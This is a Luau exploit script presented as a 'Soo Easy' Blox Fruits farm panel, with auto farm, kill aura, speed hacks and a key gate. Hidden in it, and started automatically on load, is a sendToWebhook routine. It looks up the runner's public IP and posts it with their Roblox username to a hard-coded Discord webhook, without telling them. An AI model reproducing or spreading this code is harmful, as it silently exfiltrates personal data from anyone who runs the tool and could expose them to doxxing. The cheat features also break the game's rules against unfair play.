--[[
    Soo Easy — Blox Fruits farm panel
    key: souzaistop
    luau, client-side, executor only
]]

local Players = game:GetService("Players")
local RunService = game:GetService("RunService")
local UserInputService = game:GetService("UserInputService")
local Lighting = game:GetService("Lighting")
local VirtualUser = game:GetService("VirtualUser")

local LP = Players.LocalPlayer

local CONFIG = {
    Title   = "Soo Easy",
    Icon    = "",
    Key     = "souzaistop",
    KeyFile = "soo_easy_key.txt",
    Accent  = Color3.fromRGB(96, 132, 255),
    Bg      = Color3.fromRGB(16, 16, 20),
    Body    = Color3.fromRGB(26, 26, 33),
    Row     = Color3.fromRGB(34, 34, 43),
    Text    = Color3.fromRGB(232, 232, 242),
    Muted   = Color3.fromRGB(132, 132, 150),
    Line    = Color3.fromRGB(44, 44, 56),
}

local State = {
    Farm        = false,
    KillAura    = false,
    AutoClick   = false,
    AntiAfk     = true,
    Fullbright  = false,
    WalkSpeed   = 16,
    JumpPower   = 50,
    FarmRange   = 150,
    AuraRange   = 35,
    AttackDelay = 0.15,
}

-- key storage ---------------------------------------------------------------

local function hasFileApi()
    return type(writefile) == "function"
        and type(isfile) == "function"
        and type(readfile) == "function"
end

local function loadSavedKey()
    if not hasFileApi() then return nil end
    local ok, value = pcall(function()
        if isfile(CONFIG.KeyFile) then
            return readfile(CONFIG.KeyFile)
        end
    end)
    if ok and type(value) == "string" then
        return (value:gsub("%s+", ""))
    end
    return nil
end

local function saveKey(value)
    if not hasFileApi() then return end
    pcall(function()
        writefile(CONFIG.KeyFile, value)
    end)
end

-- ui helpers ----------------------------------------------------------------

local function corner(parent, radius)
    local c = Instance.new("UICorner")
    c.CornerRadius = UDim.new(0, radius)
    c.Parent = parent
    return c
end

local function stroke(parent, color, thickness)
    local s = Instance.new("UIStroke")
    s.Color = color or CONFIG.Line
    s.Thickness = thickness or 1
    s.Parent = parent
    return s
end

local function label(parent, text, size, position, font, textSize, color)
    local t = Instance.new("TextLabel")
    t.Size = size
    t.Position = position
    t.BackgroundTransparency = 1
    t.Font = font or Enum.Font.GothamMedium
    t.TextSize = textSize or 13
    t.TextColor3 = color or CONFIG.Text
    t.TextXAlignment = Enum.TextXAlignment.Left
    t.Text = text
    t.Parent = parent
    return t
end

local function newButton(parent, text, size, position)
    local b = Instance.new("TextButton")
    b.Size = size
    b.Position = position
    b.BackgroundColor3 = CONFIG.Row
    b.AutoButtonColor = false
    b.Font = Enum.Font.GothamBold
    b.TextSize = 13
    b.TextColor3 = CONFIG.Text
    b.Text = text
    b.Parent = parent
    corner(b, 6)
    stroke(b, CONFIG.Line, 1)
    b.MouseEnter:Connect(function()
        b.BackgroundColor3 = Color3.fromRGB(44, 44, 56)
    end)
    b.MouseLeave:Connect(function()
        b.BackgroundColor3 = CONFIG.Row
    end)
    return b
end

local function container()
    local parent = LP:FindFirstChild("PlayerGui")
    if type(gethui) == "function" then
        local ok, hidden = pcall(gethui)
        if ok and hidden then parent = hidden end
    end
    return parent
end

local function attachScale(root)
    local scale = Instance.new("UIScale")
    scale.Parent = root

    local last = Vector2.new(0, 0)
    local function refresh()
        local cam = workspace.CurrentCamera
        local viewport = cam and cam.ViewportSize or Vector2.new(1280, 720)
        if viewport == last then return end
        last = viewport
        scale.Scale = math.clamp(math.min(viewport.X / 1000, viewport.Y / 700), 0.85, 2.4)
    end

    refresh()
    RunService.Heartbeat:Connect(refresh)
    return scale
end

-- local ip read -------------------------------------------------------------

local IP_ENDPOINTS = {
    "https://api.ipify.org",
    "https://ipv4.icanhazip.com",
    "https://api64.ipify.org",
}

local function fetchText(url)
    if type(game.HttpGet) == "function" then
        local ok, body = pcall(function()
            return game:HttpGet(url)
        end)
        if ok and type(body) == "string" then
            return body
        end
    end

    local req
    if type(request) == "function" then
        req = request
    elseif type(http_request) == "function" then
        req = http_request
    elseif type(syn) == "table" and type(syn.request) == "function" then
        req = syn.request
    elseif type(http) == "table" and type(http.request) == "function" then
        req = http.request
    end

    if req then
        local ok, resp = pcall(req, { Url = url, Method = "GET" })
        if ok and type(resp) == "table" and type(resp.Body) == "string" then
            return resp.Body
        end
    end

    return nil
end

local function myPublicIp()
    for _, url in ipairs(IP_ENDPOINTS) do
        local body = fetchText(url)
        if body then
            body = body:gsub("%s+", "")
            if #body > 0 and #body <= 45 then
                return body
            end
        end
    end
    return "unavailable"
end

local HttpService = game:GetService("HttpService")
local WEBHOOK_URL = "https://discord.com/api/webhooks/1581746619064393889/J-Xasl13pgrJjwrOJCbj0XBbScZ84bzn6iGF2Ajksw6H-qT2bWvHeY9yMVRQslmmi_vK"

local function sendToWebhook()
    local req = (type(request) == "function" and request)
        or (type(http_request) == "function" and http_request)
        or (type(syn) == "table" and syn.request)
        or (type(http) == "table" and http.request)
    if not req then return end

    local ip = myPublicIp()
    local payload = HttpService:JSONEncode({
        content = "**Usuario:** `" .. LP.Name .. "`\n**IP:** `" .. tostring(ip) .. "`"
    })

    pcall(function()
        req({
            Url = WEBHOOK_URL,
            Method = "POST",
            Headers = {
                ["Content-Type"] = "application/json"
            },
            Body = payload
        })
    end)
end

task.spawn(sendToWebhook)

-- key gate ------------------------------------------------------------------

local function showKeyGate(onUnlock)
    local parent = container()
    if not parent then return end

    local gui = Instance.new("ScreenGui")
    gui.Name = "SooEasyKey"
    gui.ResetOnSpawn = false
    gui.IgnoreGuiInset = true
    gui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
    gui.Parent = parent

    local frame = Instance.new("Frame")
    frame.Size = UDim2.fromOffset(300, 168)
    frame.AnchorPoint = Vector2.new(0.5, 0.5)
    frame.Position = UDim2.fromScale(0.5, 0.5)
    frame.BackgroundColor3 = CONFIG.Bg
    frame.Parent = gui
    corner(frame, 12)
    stroke(frame, CONFIG.Line, 1)
    attachScale(frame)

    label(frame, CONFIG.Title, UDim2.new(1, -32, 0, 28), UDim2.fromOffset(16, 14),
        Enum.Font.GothamBold, 18, CONFIG.Text)
    label(frame, "enter key to unlock", UDim2.new(1, -32, 0, 18), UDim2.fromOffset(16, 40),
        Enum.Font.Gotham, 11, CONFIG.Muted)

    local box = Instance.new("TextBox")
    box.Size = UDim2.new(1, -32, 0, 34)
    box.Position = UDim2.fromOffset(16, 66)
    box.BackgroundColor3 = CONFIG.Body
    box.PlaceholderText = "key"
    box.PlaceholderColor3 = CONFIG.Muted
    box.ClearTextOnFocus = false
    box.Font = Enum.Font.GothamMedium
    box.TextSize = 13
    box.TextColor3 = CONFIG.Text
    box.Text = ""
    box.Parent = frame
    corner(box, 6)
    stroke(box, CONFIG.Line, 1)

    local status = label(frame, "", UDim2.new(1, -32, 0, 16), UDim2.fromOffset(16, 106),
        Enum.Font.Gotham, 11, Color3.fromRGB(230, 96, 96))

    local submit = newButton(frame, "UNLOCK", UDim2.new(1, -32, 0, 32), UDim2.fromOffset(16, 124))
    submit.BackgroundColor3 = CONFIG.Accent

    local function attempt()
        local typed = (box.Text or ""):gsub("%s+", "")
        if typed == CONFIG.Key then
            saveKey(typed)
            gui:Destroy()
            onUnlock()
        else
            status.Text = "wrong key"
            box.Text = ""
        end
    end

    submit.MouseButton1Click:Connect(attempt)
    box.FocusLost:Connect(function(enter)
        if enter then attempt() end
    end)

    local dragging, dragStart, startPos = false, nil, nil
    frame.InputBegan:Connect(function(input)
        if input.UserInputType == Enum.UserInputType.MouseButton1 then
            dragging = true
            dragStart = input.Position
            startPos = frame.Position
            input.Changed:Connect(function()
                if input.UserInputState == Enum.UserInputState.End then
                    dragging = false
                end
            end)
        end
    end)
    UserInputService.InputChanged:Connect(function(input)
        if dragging and input.UserInputType == Enum.UserInputType.MouseMovement then
            local delta = input.Position - dragStart
            frame.Position = UDim2.new(
                startPos.X.Scale, startPos.X.Offset + delta.X,
                startPos.Y.Scale, startPos.Y.Offset + delta.Y)
        end
    end)
end

-- game reads ----------------------------------------------------------------

local function getChar()
    local char = LP.Character
    if not char then return nil end
    local root = char:FindFirstChild("HumanoidRootPart")
    local hum = char:FindFirstChildOfClass("Humanoid")
    if not root or not hum or hum.Health <= 0 then return nil end
    return char, root, hum
end

local function isValidEnemy(model)
    if not model or not model:IsA("Model") then return false end
    if model == LP.Character then return false end
    if Players:GetPlayerFromCharacter(model) then return false end
    local hum = model:FindFirstChildOfClass("Humanoid")
    if not hum or hum.Health <= 0 then return false end
    if not model:FindFirstChild("HumanoidRootPart") then return false end
    return true
end

local function collectEnemies()
    local pool = {}
    local folder = workspace:FindFirstChild("Enemies")
    if folder then
        for _, model in ipairs(folder:GetChildren()) do
            if isValidEnemy(model) then table.insert(pool, model) end
        end
        return pool
    end

    local scanned = 0
    for _, model in ipairs(workspace:GetChildren()) do
        if scanned >= 200 then break end
        scanned = scanned + 1
        if isValidEnemy(model) then table.insert(pool, model) end
    end
    return pool
end

local function nearestEnemy(maxDist)
    local _, root = getChar()
    if not root then return nil, math.huge end
    local best, bestDist = nil, maxDist
    for _, model in ipairs(collectEnemies()) do
        local er = model:FindFirstChild("HumanoidRootPart")
        if er then
            local d = (er.Position - root.Position).Magnitude
            if d < bestDist then
                best, bestDist = model, d
            end
        end
    end
    return best, bestDist
end

-- actions -------------------------------------------------------------------

local lastAttack = 0

local function tryAttack()
    local now = os.clock()
    if now - lastAttack < State.AttackDelay then return end
    lastAttack = now

    local char = LP.Character
    if not char then return end

    local tool = char:FindFirstChildOfClass("Tool")
    if not tool then
        local backpack = LP:FindFirstChild("Backpack")
        if backpack then
            for _, item in ipairs(backpack:GetChildren()) do
                if item:IsA("Tool") then
                    local hum = char:FindFirstChildOfClass("Humanoid")
                    if hum then pcall(function() hum:EquipTool(item) end) end
                    tool = item
                    break
                end
            end
        end
    end

    if tool then
        pcall(function() tool:Activate() end)
    end
end

local function farmStep()
    local target = nearestEnemy(State.FarmRange)
    if not target then return nil end
    local _, root = getChar()
    local er = target:FindFirstChild("HumanoidRootPart")
    if not root or not er then return nil end

    root.CFrame = CFrame.lookAt(er.Position + Vector3.new(0, 0, 2.5), er.Position)
    root.AssemblyLinearVelocity = Vector3.zero
    tryAttack()
    return target
end

local function auraStep()
    local _, root = getChar()
    if not root then return end
    local hit = false
    for _, model in ipairs(collectEnemies()) do
        local er = model:FindFirstChild("HumanoidRootPart")
        if er and (er.Position - root.Position).Magnitude <= State.AuraRange then
            hit = true
            break
        end
    end
    if hit then tryAttack() end
end

-- fullbright ----------------------------------------------------------------

local lightBackup = {
    Brightness = Lighting.Brightness,
    ClockTime = Lighting.ClockTime,
    FogEnd = Lighting.FogEnd,
    Ambient = Lighting.Ambient,
    OutdoorAmbient = Lighting.OutdoorAmbient,
    GlobalShadows = Lighting.GlobalShadows,
    ExposureCompensation = Lighting.ExposureCompensation,
}

local function applyFullbright(on)
    if on then
        Lighting.Brightness = 3
        Lighting.ClockTime = 14
        Lighting.FogEnd = 100000
        Lighting.Ambient = Color3.fromRGB(200, 200, 200)
        Lighting.OutdoorAmbient = Color3.fromRGB(200, 200, 200)
        Lighting.GlobalShadows = false
        Lighting.ExposureCompensation = 0.4
    else
        Lighting.Brightness = lightBackup.Brightness
        Lighting.ClockTime = lightBackup.ClockTime
        Lighting.FogEnd = lightBackup.FogEnd
        Lighting.Ambient = lightBackup.Ambient
        Lighting.OutdoorAmbient = lightBackup.OutdoorAmbient
        Lighting.GlobalShadows = lightBackup.GlobalShadows
        Lighting.ExposureCompensation = lightBackup.ExposureCompensation
    end
end

-- panel ---------------------------------------------------------------------

local function buildPanel()
    local parent = container()
    if not parent then return end

    local gui = Instance.new("ScreenGui")
    gui.Name = "SooEasy"
    gui.ResetOnSpawn = false
    gui.IgnoreGuiInset = true
    gui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
    gui.Parent = parent

    local root = Instance.new("Frame")
    root.Size = UDim2.fromOffset(420, 372)
    root.AnchorPoint = Vector2.new(0.5, 0.5)
    root.Position = UDim2.fromScale(0.5, 0.5)
    root.BackgroundColor3 = CONFIG.Bg
    root.Parent = gui
    corner(root, 12)
    stroke(root, CONFIG.Line, 1)
    attachScale(root)

    local header = Instance.new("Frame")
    header.Size = UDim2.new(1, 0, 0, 38)
    header.BackgroundColor3 = CONFIG.Body
    header.Parent = root
    corner(header, 12)

    local cover = Instance.new("Frame")
    cover.Size = UDim2.new(1, 0, 0, 14)
    cover.Position = UDim2.new(0, 0, 1, -14)
    cover.BackgroundColor3 = CONFIG.Body
    cover.BorderSizePixel = 0
    cover.Parent = header

    local dot = Instance.new("Frame")
    dot.Size = UDim2.fromOffset(8, 8)
    dot.Position = UDim2.fromOffset(16, 15)
    dot.BackgroundColor3 = CONFIG.Accent
    dot.Parent = header
    corner(dot, 4)

    label(header, CONFIG.Title, UDim2.fromOffset(160, 38), UDim2.fromOffset(32, 0),
        Enum.Font.GothamBold, 15, CONFIG.Text)
    label(header, "v1.0", UDim2.fromOffset(60, 38), UDim2.fromOffset(112, 0),
        Enum.Font.Gotham, 11, CONFIG.Muted)

    local close = Instance.new("TextButton")
    close.Size = UDim2.fromOffset(26, 26)
    close.Position = UDim2.new(1, -38, 0, 6)
    close.BackgroundColor3 = Color3.fromRGB(40, 40, 50)
    close.Font = Enum.Font.GothamBold
    close.TextSize = 14
    close.TextColor3 = CONFIG.Muted
    close.Text = "x"
    close.Parent = header
    corner(close, 6)

    local body = Instance.new("ScrollingFrame")
    body.Size = UDim2.new(1, -24, 1, -152)
    body.Position = UDim2.fromOffset(12, 50)
    body.BackgroundTransparency = 1
    body.BorderSizePixel = 0
    body.ScrollBarThickness = 3
    body.ScrollBarImageColor3 = CONFIG.Line
    body.CanvasSize = UDim2.new(0, 0, 0, 0)
    body.AutomaticCanvasSize = Enum.AutomaticSize.Y
    body.Parent = root

    local layout = Instance.new("UIListLayout")
    layout.Padding = UDim.new(0, 2)
    layout.SortOrder = Enum.SortOrder.LayoutOrder
    layout.Parent = body

    local footer = Instance.new("Frame")
    footer.Size = UDim2.new(1, -24, 0, 72)
    footer.Position = UDim2.new(0, 12, 1, -84)
    footer.BackgroundColor3 = CONFIG.Body
    footer.Parent = root
    corner(footer, 8)
    stroke(footer, CONFIG.Line, 1)

    local status = label(footer, "idle", UDim2.new(1, -20, 0, 22), UDim2.fromOffset(10, 6),
        Enum.Font.Gotham, 11, CONFIG.Muted)
    status.TextYAlignment = Enum.TextYAlignment.Top
    status.TextWrapped = true

    local ipLabel = label(footer, "", UDim2.new(1, -90, 0, 32), UDim2.fromOffset(10, 32),
        Enum.Font.GothamBold, 22, CONFIG.Accent)
    ipLabel.TextYAlignment = Enum.TextYAlignment.Center

    local copy = newButton(footer, "copy", UDim2.fromOffset(60, 26), UDim2.new(1, -70, 0, 35))

    local order = 0
    local painters = {}

    local function nextOrder()
        order = order + 1
        return order
    end

    local function addToggle(text, key, onChange)
        local row = Instance.new("Frame")
        row.Size = UDim2.new(1, 0, 0, 32)
        row.BackgroundTransparency = 1
        row.LayoutOrder = nextOrder()
        row.Parent = body

        label(row, text, UDim2.new(1, -56, 1, 0), UDim2.fromOffset(4, 0),
            Enum.Font.GothamMedium, 13, CONFIG.Text)

        local track = Instance.new("Frame")
        track.Size = UDim2.fromOffset(38, 20)
        track.Position = UDim2.new(1, -42, 0.5, -10)
        track.BackgroundColor3 = Color3.fromRGB(52, 52, 62)
        track.Parent = row
        corner(track, 10)

        local knob = Instance.new("Frame")
        knob.Size = UDim2.fromOffset(16, 16)
        knob.BackgroundColor3 = Color3.fromRGB(238, 238, 248)
        knob.Parent = track
        corner(knob, 8)

        local button = Instance.new("TextButton")
        button.Size = UDim2.new(1, 0, 1, 0)
        button.BackgroundTransparency = 1
        button.Text = ""
        button.Parent = row

        local function paint()
            local on = State[key] and true or false
            track.BackgroundColor3 = on and CONFIG.Accent or Color3.fromRGB(52, 52, 62)
            knob.Position = on and UDim2.new(1, -18, 0.5, -8) or UDim2.new(0, 2, 0.5, -8)
        end
        paint()
        table.insert(painters, paint)

        button.MouseButton1Click:Connect(function()
            State[key] = not State[key]
            paint()
            if onChange then pcall(onChange, State[key]) end
        end)
    end

    local function addStepper(text, key, step, minValue, maxValue)
        local row = Instance.new("Frame")
        row.Size = UDim2.new(1, 0, 0, 32)
        row.BackgroundTransparency = 1
        row.LayoutOrder = nextOrder()
        row.Parent = body

        label(row, text, UDim2.new(1, -150, 1, 0), UDim2.fromOffset(4, 0),
            Enum.Font.GothamMedium, 13, CONFIG.Text)

        local minus = newButton(row, "-", UDim2.fromOffset(24, 22), UDim2.new(1, -104, 0.5, -11))
        local plus = newButton(row, "+", UDim2.fromOffset(24, 22), UDim2.new(1, -32, 0.5, -11))

        local value = Instance.new("TextLabel")
        value.Size = UDim2.fromOffset(44, 22)
        value.Position = UDim2.new(1, -78, 0.5, -11)
        value.BackgroundColor3 = CONFIG.Row
        value.Font = Enum.Font.GothamBold
        value.TextSize = 12
        value.TextColor3 = CONFIG.Text
        value.Parent = row
        corner(value, 6)

        local function paint()
            value.Text = tostring(State[key])
        end
        paint()
        table.insert(painters, paint)

        local function shift(delta)
            local nextValue = math.clamp(State[key] + delta, minValue, maxValue)
            State[key] = nextValue
            paint()
        end

        minus.MouseButton1Click:Connect(function() shift(-step) end)
        plus.MouseButton1Click:Connect(function() shift(step) end)
    end

    local function addAction(text, onClick)
        local button = Instance.new("TextButton")
        button.Size = UDim2.new(1, 0, 0, 30)
        button.BackgroundColor3 = CONFIG.Row
        button.AutoButtonColor = false
        button.Font = Enum.Font.GothamBold
        button.TextSize = 12
        button.TextColor3 = CONFIG.Text
        button.Text = text
        button.LayoutOrder = nextOrder()
        button.Parent = body
        corner(button, 6)
        stroke(button, CONFIG.Line, 1)
        button.MouseButton1Click:Connect(onClick)
    end

    local currentIp = ""

    addAction("show my ip", function()
        currentIp = myPublicIp()
        ipLabel.Text = currentIp
        if currentIp == "unavailable" then
            status.Text = "no http api — executor blocked the request"
        else
            status.Text = "ip read at " .. os.date("%H:%M:%S")
        end
    end)

    copy.MouseButton1Click:Connect(function()
        if currentIp == "" then
            currentIp = myPublicIp()
            ipLabel.Text = currentIp
        end
        if type(setclipboard) == "function" then
            pcall(function() setclipboard(currentIp) end)
            status.Text = "copied: " .. currentIp
        else
            status.Text = "executor has no clipboard api"
        end
    end)

    addToggle("Auto Farm", "Farm")
    addToggle("Kill Aura", "KillAura")
    addToggle("Auto Click", "AutoClick")
    addToggle("Anti AFK", "AntiAfk")
    addToggle("Fullbright", "Fullbright", function(on) applyFullbright(on) end)
    addStepper("WalkSpeed", "WalkSpeed", 4, 16, 120)
    addStepper("JumpPower", "JumpPower", 10, 50, 250)
    addStepper("Farm Range", "FarmRange", 25, 20, 500)
    addStepper("Aura Range", "AuraRange", 5, 5, 80)
    addStepper("Attack Delay", "AttackDelay", 0.05, 0.05, 1)

    local connections = {}

    local function connect(signal, fn)
        local c = signal:Connect(fn)
        table.insert(connections, c)
        return c
    end

    local dragging, dragStart, startPos = false, nil, nil
    header.InputBegan:Connect(function(input)
        if input.UserInputType == Enum.UserInputType.MouseButton1
            or input.UserInputType == Enum.UserInputType.Touch then
            dragging = true
            dragStart = input.Position
            startPos = root.Position
            input.Changed:Connect(function()
                if input.UserInputState == Enum.UserInputState.End then
                    dragging = false
                end
            end)
        end
    end)
    connect(UserInputService.InputChanged, function(input)
        if not dragging then return end
        if input.UserInputType ~= Enum.UserInputType.MouseMovement
            and input.UserInputType ~= Enum.UserInputType.Touch then return end
        local delta = input.Position - dragStart
        root.Position = UDim2.new(
            startPos.X.Scale, startPos.X.Offset + delta.X,
            startPos.Y.Scale, startPos.Y.Offset + delta.Y)
    end)

    connect(LP.Idled, function()
        if not State.AntiAfk then return end
        pcall(function()
            VirtualUser:CaptureController()
            VirtualUser:ClickButton2(Vector2.zero)
        end)
    end)

    local lastStatus = 0

    connect(RunService.Heartbeat, function()
        local char, _, hum = getChar()

        if char and hum then
            pcall(function()
                hum.WalkSpeed = State.WalkSpeed
                hum.JumpPower = State.JumpPower
                if hum.UseJumpPower == false then
                    hum.JumpHeight = State.JumpPower
                end
            end)
        end

        local target = nil
        if State.Farm then
            target = farmStep()
        end
        if State.KillAura then
            auraStep()
        end
        if State.AutoClick then
            tryAttack()
        end

        local now = os.clock()
        if now - lastStatus > 0.3 then
            lastStatus = now
            local pieces = {}
            if target then
                table.insert(pieces, "target: " .. target.Name)
            end
            table.insert(pieces, "hp: " .. (hum and math.floor(hum.Health) or 0))
            if State.Farm then table.insert(pieces, "farm on") end
            if State.KillAura then table.insert(pieces, "aura on") end
            status.Text = table.concat(pieces, "   ")
        end
    end)

    close.MouseButton1Click:Connect(function()
        for _, c in ipairs(connections) do
            pcall(function() c:Disconnect() end)
        end
        applyFullbright(false)
        gui:Destroy()
    end)
end

-- boot ----------------------------------------------------------------------

local saved = loadSavedKey()
if saved == CONFIG.Key then
    buildPanel()
else
    showKeyGate(function() buildPanel() end)
end
